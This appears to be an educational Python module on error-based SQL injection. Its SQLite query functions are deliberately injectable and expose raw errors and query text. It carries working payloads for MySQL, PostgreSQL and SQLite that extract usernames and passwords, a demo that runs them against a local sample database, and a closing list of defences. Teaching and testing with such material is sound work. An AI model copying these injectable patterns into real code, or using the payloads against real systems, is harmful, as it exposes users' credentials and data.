"""
Error-Based SQL Injection Examples
Demonstrates error-based SQL injection for data extraction.

⚠️ WARNING: VULNERABLE CODE - FOR EDUCATIONAL PURPOSES ONLY ⚠️
"""

import sqlite3
from pathlib import Path


class ErrorBasedSQLInjection:
    """
    Demonstrates error-based SQL injection vulnerability.

    VULNERABILITY: Error-based SQL injection
    ATTACK VECTOR: Extracting data through database error messages
    """

    def __init__(self, db_path=None):
        if db_path is None:
            db_path = Path(__file__).parent.parent.parent / "data" / "sample.db"
        self.db_path = str(db_path)

    def get_user_profile(self, user_id):
        """
        VULNERABLE: Gets user profile with error-based injection vulnerability.

        Example exploits (MySQL/PostgreSQL):
            MySQL: "1 AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT username FROM users LIMIT 1), 0x3a, FLOOR(RAND()*2)) x FROM information_schema.tables GROUP BY x) y)"
            PostgreSQL: "1 AND 1=CAST((SELECT username FROM users LIMIT 1) AS INTEGER)"

        SQLite has limited error messages, but can still leak info through type errors.
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Error-based injection - errors are displayed to user
        query = f"SELECT * FROM users WHERE id = {user_id}"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            result = cursor.fetchone()
            conn.close()

            if result:
                return {
                    'success': True,
                    'data': {
                        'id': result[0],
                        'username': result[1],
                        'email': result[3],
                        'role': result[4]
                    }
                }
            else:
                return {'success': False, 'message': 'User not found'}

        except sqlite3.Error as e:
            conn.close()
            # VULNERABILITY: Detailed error message exposed to user
            return {
                'success': False,
                'error': str(e),
                'message': f'Database error: {str(e)}'
            }

    def search_by_email(self, email):
        """
        VULNERABLE: Searches by email with verbose error reporting.

        Example exploit:
            email = "' AND 1=CAST((SELECT password FROM users WHERE username='admin') AS INTEGER) AND '1'='1"

        This would trigger an error containing the password value.
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: String injection with error exposure
        query = f"SELECT id, username, email FROM users WHERE email = '{email}'"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            results = cursor.fetchall()
            conn.close()
            return {'success': True, 'data': results}

        except sqlite3.Error as e:
            conn.close()
            # VULNERABILITY: Full error details exposed
            return {
                'success': False,
                'error': str(e),
                'query': query,  # VERY BAD: Exposing the query
                'message': f'Search failed: {str(e)}'
            }

    def update_user_status(self, user_id, status):
        """
        VULNERABLE: Updates user with error-based injection point.

        Example exploit:
            user_id = "1 AND 1=CAST((SELECT GROUP_CONCAT(username||':'||password) FROM users) AS INTEGER)"
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Error messages reveal data
        query = f"UPDATE users SET is_active = {status} WHERE id = {user_id}"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            conn.commit()
            affected = cursor.rowcount
            conn.close()

            return {
                'success': True,
                'message': f'Updated {affected} user(s)'
            }

        except sqlite3.Error as e:
            conn.close()
            # VULNERABILITY: Error details leaked
            return {
                'success': False,
                'error': str(e),
                'error_code': e.__class__.__name__,
                'query': query
            }


class ErrorBasedAttackTechniques:
    """Demonstrates error-based attack techniques."""

    def __init__(self):
        self.error_sqli = ErrorBasedSQLInjection()

    def demonstrate_basic_error_injection(self):
        """Demonstrates basic error-based injection."""
        print("\n[TECHNIQUE 1] Basic Error-Based Injection")
        print("-" * 70)

        print("\n  Normal query:")
        result = self.error_sqli.get_user_profile(1)
        print(f"  Result: {result}")

        print("\n  Malformed query to trigger error:")
        result = self.error_sqli.get_user_profile("1'")
        print(f"  Result: {result}")
        print(f"  Note: Error message reveals SQL syntax")

    def demonstrate_mysql_error_techniques(self):
        """Shows MySQL-specific error-based techniques."""
        print("\n[TECHNIQUE 2] MySQL Error-Based Payloads")
        print("-" * 70)

        payloads = [
            {
                'name': 'EXTRACTVALUE Function',
                'payload': "1 AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT username FROM users LIMIT 1), 0x7e))",
                'description': 'Uses EXTRACTVALUE to force error with data'
            },
            {
                'name': 'UPDATEXML Function',
                'payload': "1 AND UPDATEXML(1, CONCAT(0x7e, (SELECT password FROM users LIMIT 1), 0x7e), 1)",
                'description': 'Uses UPDATEXML to extract data via error'
            },
            {
                'name': 'Double Query',
                'payload': "1 AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT username FROM users LIMIT 1), FLOOR(RAND()*2)) x FROM information_schema.tables GROUP BY x) y)",
                'description': 'Leverages GROUP BY duplicate key error'
            },
            {
                'name': 'BIGINT Overflow',
                'payload': "1 AND (SELECT * FROM (SELECT(COUNT(*)), CONCAT((SELECT username FROM users LIMIT 1), 0x7e, FLOOR(RAND()*2)) x FROM information_schema.tables GROUP BY x) y)",
                'description': 'Exploits BIGINT overflow errors'
            }
        ]

        print("\n  These payloads work on MySQL to extract data through errors:\n")
        for p in payloads:
            print(f"  {p['name']}:")
            print(f"    Description: {p['description']}")
            print(f"    Payload: {p['payload']}\n")

    def demonstrate_postgresql_error_techniques(self):
        """Shows PostgreSQL-specific error-based techniques."""
        print("\n[TECHNIQUE 3] PostgreSQL Error-Based Payloads")
        print("-" * 70)

        payloads = [
            {
                'name': 'CAST Error',
                'payload': "1 AND 1=CAST((SELECT username FROM users LIMIT 1) AS INTEGER)",
                'description': 'Forces type conversion error with data'
            },
            {
                'name': 'XML Error',
                'payload': "1 AND 1=CAST((SELECT username FROM users LIMIT 1) AS XML)",
                'description': 'Uses XML casting to trigger error'
            },
            {
                'name': 'Array Index Error',
                'payload': "1 AND 1=(SELECT CASE WHEN (1=1) THEN CAST(1/(SELECT 0) AS TEXT) ELSE NULL END)",
                'description': 'Division by zero with data extraction'
            }
        ]

        print("\n  These payloads work on PostgreSQL to extract data:\n")
        for p in payloads:
            print(f"  {p['name']}:")
            print(f"    Description: {p['description']}")
            print(f"    Payload: {p['payload']}\n")

    def demonstrate_sqlite_error_leakage(self):
        """Demonstrates SQLite error information leakage."""
        print("\n[TECHNIQUE 4] SQLite Error Information Leakage")
        print("-" * 70)

        test_cases = [
            {
                'name': 'Syntax Error',
                'input': "1' AND '1'='1",
                'expected': 'Reveals SQL syntax structure'
            },
            {
                'name': 'Table Discovery',
                'input': "1 AND (SELECT 1 FROM nonexistent_table)",
                'expected': 'Error reveals if table exists or not'
            },
            {
                'name': 'Column Discovery',
                'input': "1 AND (SELECT nonexistent_column FROM users)",
                'expected': 'Error reveals column existence'
            },
            {
                'name': 'Subquery Error',
                'input': "1 AND (SELECT COUNT(*) FROM users) > 100000",
                'expected': 'No error = condition false, reveals data'
            }
        ]

        print("\n  Testing SQLite error leakage:\n")
        for test in test_cases:
            print(f"  {test['name']}:")
            result = self.error_sqli.get_user_profile(test['input'])
            print(f"    Input: {test['input']}")
            print(f"    Expected: {test['expected']}")
            if 'error' in result:
                print(f"    Error leaked: {result.get('error', 'N/A')}")
            print()

    def demonstrate_information_disclosure(self):
        """Demonstrates various information disclosure through errors."""
        print("\n[TECHNIQUE 5] Information Disclosure Through Errors")
        print("-" * 70)

        print("\n  Types of information that can leak through errors:")
        print("""
  1. Database type and version
  2. Database structure (table and column names)
  3. File paths on the server
  4. SQL query structure
  5. Data type information
  6. Constraint violations revealing data
  7. Foreign key relationships
  8. Trigger information
        """)

        print("\n  Example: Attempting to discover database structure")
        result = self.error_sqli.search_by_email("' AND (SELECT 1 FROM sqlite_master) AND '1'='1")
        print(f"  Result: {result}")


def demonstrate_error_based_sqli():
    """Demonstrates error-based SQL injection attacks."""
    print("\n" + "="*70)
    print("ERROR-BASED SQL INJECTION DEMONSTRATION")
    print("="*70)

    techniques = ErrorBasedAttackTechniques()

    # Demonstrate different techniques
    techniques.demonstrate_basic_error_injection()
    techniques.demonstrate_mysql_error_techniques()
    techniques.demonstrate_postgresql_error_techniques()
    techniques.demonstrate_sqlite_error_leakage()
    techniques.demonstrate_information_disclosure()

    # Educational content
    print("\n[EDUCATIONAL] Error-Based Injection Key Concepts")
    print("-" * 70)
    print("""
  How error-based injection works:
  1. Attacker crafts query that causes intentional error
  2. Error message includes sensitive data from database
  3. Data is extracted through error messages
  4. Often faster than blind injection techniques

  Common vulnerable error scenarios:
  - Detailed SQL error messages displayed to users
  - Database version information in errors
  - Table/column names in constraint violation errors
  - Data type conversion errors with actual data
  - File path disclosure in errors

  Defense strategies:
  - Use parameterized queries (prevents injection)
  - Implement generic error messages for users
  - Log detailed errors server-side only
  - Disable detailed error reporting in production
  - Use custom error pages
  - Implement proper exception handling
  - Never expose database schema in errors
    """)

    print("\n" + "="*70)


if __name__ == "__main__":
    demonstrate_error_based_sqli()
